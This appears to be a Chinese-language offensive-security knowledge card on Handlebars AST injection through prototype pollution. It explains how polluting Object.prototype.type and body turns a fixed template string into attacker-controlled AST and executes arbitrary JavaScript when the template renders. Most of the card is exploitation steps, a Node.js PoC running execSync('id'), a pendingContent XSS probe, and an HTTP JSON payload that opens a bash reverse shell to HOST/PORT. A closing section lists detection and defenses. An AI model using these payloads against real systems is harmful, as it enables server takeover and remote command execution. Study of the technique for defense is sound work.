---
id: web-nodejs-prototype-pollution-handlebars-ast-injection-type-body
title: Handlebars 原型污染 AST 注入：污染 Object.prototype.type/body 让字符串模板被当作 Program AST，NumberLiteral.value 拼入生成代码触发 RCE
type: scenario
domain: web
path: web/nodejs/prototype-pollution
description: 存在原型链污染时，污染 Object.prototype.type=Program 与 body，使 Handlebars.compile 把普通字符串当作已解析 AST，注入的 MustacheStatement/NumberLiteral 中任意 JS 表达式在模板函数执行时运行；pendingContent 可用于黑盒指纹与输出注入。
technique: handlebars-prototype-pollution-ast-injection
tags:
- nodejs
- handlebars
- prototype-pollution
- ast-injection
- template-engine
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V884
  verified_at: '2026-11-17T01:59:12+08:00'
  notes: 已对照原文（p6.is AST Injection 中文转述）核对：pendingContent 污染探测器与 appendContent/pushSource 代码、Object.prototype.type='Program'+body 注入 MustacheStatement/NumberLiteral、parseWithoutProcessing 短路、flat.unflatten 的 __proto__ 键入口、Express /vulnerable 与反弹 shell 截图（img06/09）均与原文一致；原文本地演示用 precompile+eval 展示生成代码，卡片改用 compile+render 对应原文 HTTP 端到端利用，机制等价；9张图均为流程图/下载量/nc 反弹截图，无额外信息。原文未标注受影响版本，未设 versions。dedup：与 web-nodejs-ssti-handlebars-ast-injection 同 sink 但入口不同（原型污染 vs 直接对象），与 pug/jade 卡不同引擎，判并列合理。未验证点：未本机复跑 PoC（依赖旧版 flat / handlebars）。
url: /docs/web/nodejs/prototype-pollution/web-nodejs-prototype-pollution-handlebars-ast-injection-type-body/
draft: false
kb_aliases:
- Handlebars AST 注入
- Object.prototype.type Program
- pendingContent 探测
- handlebars 原型污染 RCE
- NumberLiteral.value 代码注入
---

# 一句话结论

当 Node.js 应用存在原型链污染、且同进程内用 Handlebars 编译模板（模板内容可以完全固定）时，污染 `Object.prototype.type = 'Program'` 与 `Object.prototype.body`，可让 `Handlebars.compile` 把传入的普通字符串误判为「已解析的 Program AST」，跳过 lexer/parser 直接进入 compiler；注入的 `MustacheStatement` 中 `NumberLiteral.value` 被原样拼进生成代码，模板函数一旦渲染即执行任意 JS（RCE）。

# 原理

- Handlebars 流水线：模板字符串 → lexer/parser 生成 AST → compiler.js 遍历 AST → javascript-compiler.js 生成模板函数源码 → `new Function` 执行。`compile` 同时接受字符串和 `type === 'Program'` 的 AST 对象两种输入。
- `compiler/base.js` 的 `parseWithoutProcessing(input, options)` 开头即判断 `if (input.type === 'Program') return input;`。JS 中对原始字符串取属性会装箱为 String 对象，属性查找沿 `String.prototype → Object.prototype` 上溯；因此污染 `Object.prototype.type = 'Program'` 后，任何字符串 `input.type` 都为 `'Program'`，该字符串被当成 AST 原样返回，完全跳过分词、语法解析与结构校验。
- 随后 `compiler.js` 的 `accept` 按 `node.type` 分发，命中 `Program(program)`；函数体读取 `program.body`——对字符串而言自身没有 `body`，于是沿原型链取到被污染的 `Object.prototype.body`，攻击者注入的节点数组被当作模板 AST 遍历。
- `MustacheStatement` 的参数走 `NumberLiteral` 分支，`pushLiteral` 直接把 `value` 拼入生成代码，不做类型/转义校验；正常 value 是数字，攻击者给字符串即成为任意 JS 表达式，在模板函数被调用（渲染）时执行。
- 旁路：`javascript-compiler.js` 的 `appendContent` 读取 `this.pendingContent`（实例属性缺失时同样落到 `Object.prototype`），污染 `Object.prototype.pendingContent` 会让每个模板输出前面被拼上该字符串（`quotedString` 转义后作为内容输出），可用于黑盒确认目标使用 Handlebars，并可作为模板输出注入/XSS。

# 触发条件

- 目标 Node.js 应用存在任意原型链污染入口（如 `flat.unflatten`、`lodash.merge` 类深合并、`__proto__` 键透传等），污染可在进程内持久化或与编译同请求发生。
- 同一进程内以 Handlebars 编译模板并执行生成的模板函数；模板文本本身可以固定，攻击者不需要控制模板内容。
- 与「直接把用户可控对象传给 `Handlebars.compile`」的直接 AST 对象注入不同，本场景的入口是原型链污染，编译输入仍是普通字符串。

# 利用步骤

1. 探测：若存在原型污染入口，污染 `Object.prototype.pendingContent = '<script>alert(origin)</script>'`，观察任意 Handlebars 渲染输出是否被前缀注入，确认引擎与污染可达。
2. 构造注入 AST：`type: MustacheStatement`，`params[0] = {type: NumberLiteral, value: "<任意 JS 表达式>"}`，`path: 0`，`loc` 给 0 即可。
3. 通过污染入口写入 `__proto__.type = 'Program'` 与 `__proto__.body = [上述节点]`（如 `flat.unflatten` 的 JSON 键路径）。
4. 触发任意 `Handlebars.compile(固定模板)` 后的渲染调用，表达式执行；无回显时用反弹 shell、外带或写文件。

# PoC

```js
const Handlebars = require('handlebars');

// 探测：污染 pendingContent 影响所有模板输出
Object.prototype.pendingContent = '<script>alert(origin)</script>';
const t = Handlebars.compile('Hello {{ msg }}');
console.log(t({msg: 'posix'})); // <script>alert(origin)</script>Hello posix

// RCE：污染 type/body 让字符串被当作 Program AST
Object.prototype.type = 'Program';
Object.prototype.body = [{
  type: 'MustacheStatement',
  path: 0,
  params: [{
    type: 'NumberLiteral',
    value: "console.log(process.mainModule.require('child_process').execSync('id').toString())"
  }],
  loc: {start: 0, end: 0}
}];
const template = Handlebars.compile('Hello {{ msg }}'); // 字符串输入被误判为 AST
template({msg: 'posix'}); // 渲染时执行 id
```

HTTP 侧（Express + `flat.unflatten`）：先 POST `/vulnerable` 提交

```json
{
  "__proto__.type": "Program",
  "__proto__.body": [{
    "type": "MustacheStatement",
    "path": 0,
    "params": [{
      "type": "NumberLiteral",
      "value": "process.mainModule.require('child_process').execSync(`bash -c 'bash -i >& /dev/tcp/HOST/PORT 0>&1'`)"
    }],
    "loc": {"start": 0, "end": 0}
  }]
}
```

再访问任意执行 `Handlebars.compile(固定字符串)` 并渲染的路由，即可获得命令执行/反弹 shell。

# 变体与关联

- `pendingContent` 只影响输出内容，属指纹探测/输出注入（XSS）；`type`/`body` 污染进入 compiler 才是 RCE。
- 与现有「Handlebars 编译 AST 对象注入」卡的区别：那条链要求用户可控对象直接进入 `compile`（如 `req.query.x` 的嵌套对象）；本卡是原型链污染让普通字符串「变成」AST，模板固定、无对象输入也能打，入口与触发条件不同、sink 相同（`parseWithoutProcessing` 的 `type === 'Program'` 短路）。
- 与 pug 的 `block`/`node.line` 注入、Jade 的 `self`/`line` 注入同属「模板引擎编译期属性注入」家族：共同前提都是原型链污染。

# 检测与防御

- 根治原型链污染：拒绝 `__proto__`/`constructor`/`prototype` 键，使用 `Object.create(null)`/冻结原型，及时升级 `flat` 等存在污染历史的依赖。
- 应用层校验：传给 `Handlebars.compile` 的必须为字符串（`typeof input === 'string'`），编译前后对 AST 节点类型与 `NumberLiteral.value` 做白名单校验。
- 检测：请求体含 `__proto__`、`constructor.prototype` 等键；渲染进程出现异常 `child_process`/`execSync` 调用栈；模板输出被意外前缀（pendingContent 污染特征）。
